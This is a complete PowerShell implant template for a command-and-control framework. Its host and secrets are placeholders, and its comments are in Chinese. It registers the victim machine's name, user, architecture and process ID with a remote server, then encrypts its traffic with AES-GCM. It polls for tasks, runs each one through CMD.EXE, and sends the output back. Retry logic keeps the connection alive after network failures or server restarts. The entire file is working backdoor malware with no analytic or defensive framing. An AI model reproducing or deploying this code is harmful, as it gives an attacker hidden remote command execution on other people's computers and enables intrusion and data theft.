$ErrorActionPreference = 'Stop'
$BASE = {{BASE}}
$PATHTOK = {{PATH}}
$TOKEN = {{TOKEN}}
$SECRET = [Text.Encoding]::UTF8.GetBytes({{SECRET}})
[int]$POLL = {{POLL}}

function ConvertTo-B64([byte[]]$b) { [Convert]::ToBase64String($b) }
function Hmac([byte[]]$key, [byte[]]$data) {
  $h = [Security.Cryptography.HMACSHA256]::new($key); $h.ComputeHash($data)
}
function Hkdf([byte[]]$secret, [byte[]]$salt, [byte[]]$info, [int]$n) {
  [byte[]]$prk = Hmac $salt $secret
  $out = [Collections.Generic.List[byte]]::new(); [byte[]]$t = @(); $i = 1
  while ($out.Count -lt $n) {
    $buf = [Collections.Generic.List[byte]]::new()
    $buf.AddRange($t); $buf.AddRange($info); $buf.Add([byte]$i)
    [byte[]]$t = Hmac $prk $buf.ToArray(); $out.AddRange($t); $i++
  }
  return $out.GetRange(0, $n).ToArray()
}
function Post-Json([string]$path, $obj, [hashtable]$headers) {
  $json = if ($obj -is [string]) { $obj } else { $obj | ConvertTo-Json -Compress -Depth 8 }
  $body = [Text.Encoding]::UTF8.GetBytes($json)
  Invoke-RestMethod -Method Post -Uri ($BASE + '/c2/' + $PATHTOK + '/' + $path) -Body $body -ContentType 'application/json' -Headers $headers -TimeoutSec 30
}
function Seal($obj) {
  $aes = [Security.Cryptography.AesGcm]::new($KEY)
  $nonce = [byte[]]::new(12); [Security.Cryptography.RandomNumberGenerator]::Fill($nonce)
  $pt = [Text.Encoding]::UTF8.GetBytes(($obj | ConvertTo-Json -Compress -Depth 8))
  $ct = [byte[]]::new($pt.Length); $tag = [byte[]]::new(16)
  $aes.Encrypt($nonce, $pt, $ct, $tag)
  $all = [byte[]]::new(12 + $ct.Length + 16)
  [Array]::Copy($nonce, 0, $all, 0, 12); [Array]::Copy($ct, 0, $all, 12, $ct.Length); [Array]::Copy($tag, 0, $all, 12 + $ct.Length, 16)
  return (ConvertTo-B64 $all)
}
function OpenEnv([string]$data) {
  $raw = [Convert]::FromBase64String($data)
  $aes = [Security.Cryptography.AesGcm]::new($KEY)
  $ct = [byte[]]::new($raw.Length - 28); $tag = [byte[]]::new(16)
  [Array]::Copy($raw, 12, $ct, 0, $ct.Length); [Array]::Copy($raw, 12 + $ct.Length, $tag, 0, 16)
  $pt = [byte[]]::new($ct.Length); $aes.Decrypt($raw[0..11], $ct, $tag, $pt)
  return [Text.Encoding]::UTF8.GetString($pt) | ConvertFrom-Json
}

function Register-Implant {
  $reg = @{payload_token=$TOKEN; ts=[int][DateTimeOffset]::UtcNow.ToUnixTimeSeconds(); nonce=[guid]::NewGuid().ToString('N');
    host=[Environment]::MachineName; username=[Environment]::UserName; os='windows';
    arch=$env:PROCESSOR_ARCHITECTURE; pid=$PID} | ConvertTo-Json -Compress
  $regBytes = [Text.Encoding]::UTF8.GetBytes($reg)
  $sig = -join ((Hmac $SECRET $regBytes) | ForEach-Object { $_.ToString('x2') })
  return (Post-Json 'register' $reg @{'X-C2-Sign'=$sig})
}
# 启动注册遇到网络抖动/监听器重启不能直接退出：指数退避重试（时间戳/签名
# 每次重算，避免超出服务端 ±5 分钟窗口）。Establish 同时用于「旧 SID 失效」后的重注册。
function Establish {
  $script:SID = $null
  $script:regDelay = 5
  while (-not $script:SID) {
    try { $script:SID = (Register-Implant).session_id }
    catch { Start-Sleep -Seconds $script:regDelay; if ($script:regDelay -lt 60) { $script:regDelay = [Math]::Min($script:regDelay * 2, 60) } }
  }
  $script:KEY = [byte[]](Hkdf $SECRET ([Text.Encoding]::UTF8.GetBytes($PATHTOK)) ([Text.Encoding]::UTF8.GetBytes('c2-session-v1:' + $script:SID)) 32)
  $script:SEQ = 0
}
Establish
function Send([string]$path, $obj) {
  $script:SEQ++
  $obj | Add-Member -NotePropertyName ts -NotePropertyValue ([int][DateTimeOffset]::UtcNow.ToUnixTimeSeconds()) -Force
  $obj | Add-Member -NotePropertyName seq -NotePropertyValue $script:SEQ -Force
  return Post-Json ($path + '?sid=' + $script:SID) @{data=(Seal $obj)} @{}
}
WHILE  ( $TRUE )  {
  try {
    $resp = Send 'poll' @{}
    $envObj = OpenEnv $resp.data
    foreach ($t in @($envObj.tasks)) {
      if (-not $t) { continue }
      $out = (& CMD.EXE  /C  $t.command 2>&1 | Out-String)
      if ($out.Length -gt 524288) { $out = $out.Substring(0, 524288) }
      Send 'result' @{task_id=$t.id; status='done'; output=$out; error=''; truncated=$false} | Out-Null
    }
    start-sleep  -seconds  $POLL
  } catch {
    $code = 0
    try { $code = [int]$_.Exception.Response.StatusCode } catch {}
    if ($code -eq 401) {
      # 服务端重启后内存会话失效：重新注册换新 SID/KEY，而不是永久空转。
      try { Establish } catch {}
    } else {
      Start-Sleep -Seconds ([Math]::Max(5, [int]$POLL))
    }
  }
}
